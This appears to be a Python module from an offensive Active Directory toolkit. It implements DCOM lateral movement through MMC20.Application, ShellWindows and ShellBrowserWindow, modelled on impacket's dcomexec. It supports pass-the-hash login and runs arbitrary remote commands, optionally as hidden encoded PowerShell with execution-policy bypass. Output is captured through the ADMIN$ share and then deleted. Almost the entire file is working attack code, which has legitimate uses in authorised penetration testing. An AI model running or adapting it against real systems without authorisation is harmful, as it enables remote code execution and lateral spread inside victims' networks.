"""DCOMEXEC-style command execution (lateral.dcomexec, DESIGN.md §9 P2
"lateral movement v1"). Drives one of three stock DCOM automation objects
(MMC20.Application, ShellWindows, ShellBrowserWindow — Matt Nelson's
"lateral movement via DCOM" research) to call its ExecuteShellCommand/
ShellExecute method once. Output capture uses the same share-redirection
trick smbexec.py/wmiexec.py use: stdout/stderr land in a file on an admin
share (default ADMIN$), read back over a plain SMB connection, then deleted.

No Kerberos support: these objects are hosted in the caller's own user
session and don't accept HOST/<target> service tickets (see dcomexec.py's
own docstring) — connect() refuses -k/--kerberos outright, the same policy
winrm_client.py already applies to its own unsupported auth mode.
"""
from __future__ import annotations

import time
from base64 import b64encode
from dataclasses import dataclass
from typing import Optional

from froot.domains.ad.proto.auth import AuthContext

try:
    from impacket.dcerpc.v5.dcom.oaut import (
        DISPATCH_METHOD,
        DISPATCH_PROPERTYGET,
        DISPPARAMS,
        IDispatch,
        IID_IDispatch,
        VARENUM,
        VARIANT,
        string_to_bin,
    )
    from impacket.dcerpc.v5.dcomrt import (
        FLAGS_OBJREF_CUSTOM,
        FLAGS_OBJREF_EXTENDED,
        FLAGS_OBJREF_HANDLER,
        FLAGS_OBJREF_STANDARD,
        INTERFACE,
        OBJREF,
        OBJREF_CUSTOM,
        OBJREF_EXTENDED,
        OBJREF_HANDLER,
        OBJREF_STANDARD,
        DCOMConnection,
        IRemUnknown2,
    )
    from impacket.dcerpc.v5.dtypes import NULL
    from impacket.smbconnection import SMBConnection
except ImportError:  # pragma: no cover - exercised only when impacket is absent
    DCOMConnection = None
    NULL = None
    SMBConnection = None


class DcomexecError(Exception):
    pass


@dataclass
class ExecResult:
    output: str


_OBJECTS = {
    "mmc20": "49B2791A-B1AE-4C90-9B8E-E860BA07F889",
    "shellwindows": "9BA05972-F6A8-11CF-A442-00A0C90A8F39",
    "shellbrowserwindow": "C08AFD90-F2A1-11D1-8455-00A0C91F3880",
}


class DcomexecClient:
    def __init__(self, target: str, auth: AuthContext, *, share: str = "ADMIN$", dcom_object: str = "mmc20") -> None:
        if DCOMConnection is None:
            raise DcomexecError("the 'impacket' package is required for exec support — pip install impacket")
        if auth.use_kerberos:
            raise DcomexecError(
                "Kerberos auth isn't supported by these DCOM objects (see module docstring) — "
                "use -p/--password or -H/--hash"
            )
        if dcom_object not in _OBJECTS:
            raise DcomexecError(f"unknown --object '{dcom_object}' — choose one of {', '.join(_OBJECTS)}")
        self.target = target
        self.auth = auth
        self.share = share
        self.dcom_object = dcom_object
        self._dcom = None
        self._smb: Optional["SMBConnection"] = None
        self._exec_method = None  # (iface, dispid)
        self._pwd = "C:\\windows\\system32"

    @staticmethod
    def _get_interface(parent_iface, resp) -> "IRemUnknown2":
        raw = b"".join(resp)
        obj_ref_type = OBJREF(raw)["flags"]
        if obj_ref_type == FLAGS_OBJREF_CUSTOM:
            obj_ref = OBJREF_CUSTOM(raw)
        elif obj_ref_type == FLAGS_OBJREF_HANDLER:
            obj_ref = OBJREF_HANDLER(raw)
        elif obj_ref_type == FLAGS_OBJREF_STANDARD:
            obj_ref = OBJREF_STANDARD(raw)
        elif obj_ref_type == FLAGS_OBJREF_EXTENDED:
            obj_ref = OBJREF_EXTENDED(raw)
        else:
            raise DcomexecError(f"unknown OBJREF type 0x{obj_ref_type:x}")
        return IRemUnknown2(
            INTERFACE(
                parent_iface.get_cinstance(), None, parent_iface.get_ipidRemUnknown(), obj_ref["std"]["ipid"],
                oxid=obj_ref["std"]["oxid"], oid=obj_ref["std"]["oxid"], target=parent_iface.get_target(),
            )
        )

    def connect(self) -> "DcomexecClient":
        host = self.auth.dc_ip or self.target

        self._smb = SMBConnection(host, host)
        if self.auth.nt_hash:
            self._smb.login(
                self.auth.username, "", self.auth.domain,
                lmhash=self.auth.lm_hash, nthash=self.auth.nt_hash_only,
            )
        else:
            self._smb.login(self.auth.username, self.auth.password or "", self.auth.domain)

        self._dcom = DCOMConnection(
            host, self.auth.username, self.auth.password or "", self.auth.domain,
            self.auth.lm_hash, self.auth.nt_hash_only, self.auth.aes_key or "", oxidResolver=True,
        )

        empty_params = DISPPARAMS(None, False)
        empty_params["rgvarg"] = NULL
        empty_params["rgdispidNamedArgs"] = NULL
        empty_params["cArgs"] = 0
        empty_params["cNamedArgs"] = 0

        try:
            iface = self._dcom.CoCreateInstanceEx(string_to_bin(_OBJECTS[self.dcom_object]), IID_IDispatch)
            root = IDispatch(iface)

            if self.dcom_object == "shellwindows":
                resp = root.GetIDsOfNames(("Item",))
                resp = root.Invoke(resp[0], 0x409, DISPATCH_METHOD, empty_params, 0, [], [])
            else:  # mmc20 / shellbrowserwindow both start from .Document
                resp = root.GetIDsOfNames(("Document",))
                resp = root.Invoke(resp[0], 0x409, DISPATCH_PROPERTYGET, empty_params, 0, [], [])

            item_or_doc = IDispatch(self._get_interface(root, resp["pVarResult"]["_varUnion"]["pdispVal"]["abData"]))

            if self.dcom_object == "shellwindows":
                resp = item_or_doc.GetIDsOfNames(("Document",))
                resp = item_or_doc.Invoke(resp[0], 0x409, DISPATCH_PROPERTYGET, empty_params, 0, [], [])
                document = IDispatch(self._get_interface(item_or_doc, resp["pVarResult"]["_varUnion"]["pdispVal"]["abData"]))
            else:
                document = item_or_doc

            if self.dcom_object == "mmc20":
                resp = document.GetIDsOfNames(("ActiveView",))
                resp = document.Invoke(resp[0], 0x409, DISPATCH_PROPERTYGET, empty_params, 0, [], [])
                active_view = IDispatch(self._get_interface(document, resp["pVarResult"]["_varUnion"]["pdispVal"]["abData"]))
                method_id = active_view.GetIDsOfNames(("ExecuteShellCommand",))[0]
            else:
                resp = document.GetIDsOfNames(("Application",))
                resp = document.Invoke(resp[0], 0x409, DISPATCH_PROPERTYGET, empty_params, 0, [], [])
                active_view = IDispatch(self._get_interface(document, resp["pVarResult"]["_varUnion"]["pdispVal"]["abData"]))
                method_id = active_view.GetIDsOfNames(("ShellExecute",))[0]

            self._exec_method = (active_view, method_id)
        except Exception as exc:
            raise DcomexecError(f"DCOM object negotiation failed: {exc}") from exc
        return self

    @staticmethod
    def _bstr_arg(value: str) -> "VARIANT":
        arg = VARIANT(None, False)
        arg["clSize"] = 5
        arg["vt"] = VARENUM.VT_BSTR
        arg["_varUnion"]["tag"] = VARENUM.VT_BSTR
        arg["_varUnion"]["bstrVal"]["asData"] = value
        return arg

    def exec(self, command: str, shell_type: str = "cmd") -> ExecResult:
        if self._exec_method is None:
            raise DcomexecError("not connected — call connect() first")

        if shell_type == "powershell":
            data = '$ProgressPreference="SilentlyContinue";' + command
            data = "powershell.exe -NoP -NoL -sta -NonI -W Hidden -Exec Bypass -Enc " + b64encode(
                data.encode("utf-16le")
            ).decode()
        else:
            data = command

        output_name = "\\__" + str(time.time())[:9].replace(".", "")
        command_str = f"/Q /c {data} 1> \\\\127.0.0.1\\{self.share}{output_name} 2>&1"
        shell_str = "cmd.exe"

        active_view, method_id = self._exec_method
        params = DISPPARAMS(None, False)
        params["rgdispidNamedArgs"] = NULL
        params["cNamedArgs"] = 0

        # Arg order/reversal below matches dcomexec.py's own RemoteShell vs.
        # RemoteShellMMC20.execute_remote() exactly — the two object families
        # take their (shell, command, pwd) triple in a different DISPPARAMS
        # layout and MMC20's ExecuteShellCommand takes two extra fixed args.
        if self.dcom_object == "mmc20":
            params["cArgs"] = 5
            for arg in (
                self._bstr_arg("0"), self._bstr_arg(""), self._bstr_arg(self._pwd),
                self._bstr_arg(command_str), self._bstr_arg(shell_str),
            ):
                params["rgvarg"].append(arg)
        else:
            params["cArgs"] = 4
            for arg in (
                self._bstr_arg("7"), self._bstr_arg(command_str), self._bstr_arg(self._pwd), self._bstr_arg(shell_str),
            ):
                params["rgvarg"].append(arg)

        try:
            active_view.Invoke(method_id, 0x409, DISPATCH_METHOD, params, 0, [], [])
        except Exception as exc:
            raise DcomexecError(f"ExecuteShellCommand/ShellExecute invoke failed: {exc}") from exc

        output = self._read_output(output_name)
        return ExecResult(output=output)

    def _read_output(self, output_name: str) -> str:
        chunks: list[bytes] = []
        tries = 10
        while tries > 0:
            try:
                self._smb.getFile(self.share, output_name, chunks.append)
                break
            except Exception as exc:
                if "SHARING" in str(exc).upper():
                    time.sleep(1)
                    tries -= 1
                    continue
                raise DcomexecError(f"could not read command output: {exc}") from exc
        else:
            raise DcomexecError("timed out waiting for command output")
        try:
            self._smb.deleteFile(self.share, output_name)
        except Exception:
            pass
        return b"".join(chunks).decode(errors="replace")

    def close(self) -> None:
        if self._smb is not None:
            try:
                self._smb.logoff()
            except Exception:
                pass
        if self._dcom is not None:
            try:
                self._dcom.disconnect()
            except Exception:
                pass
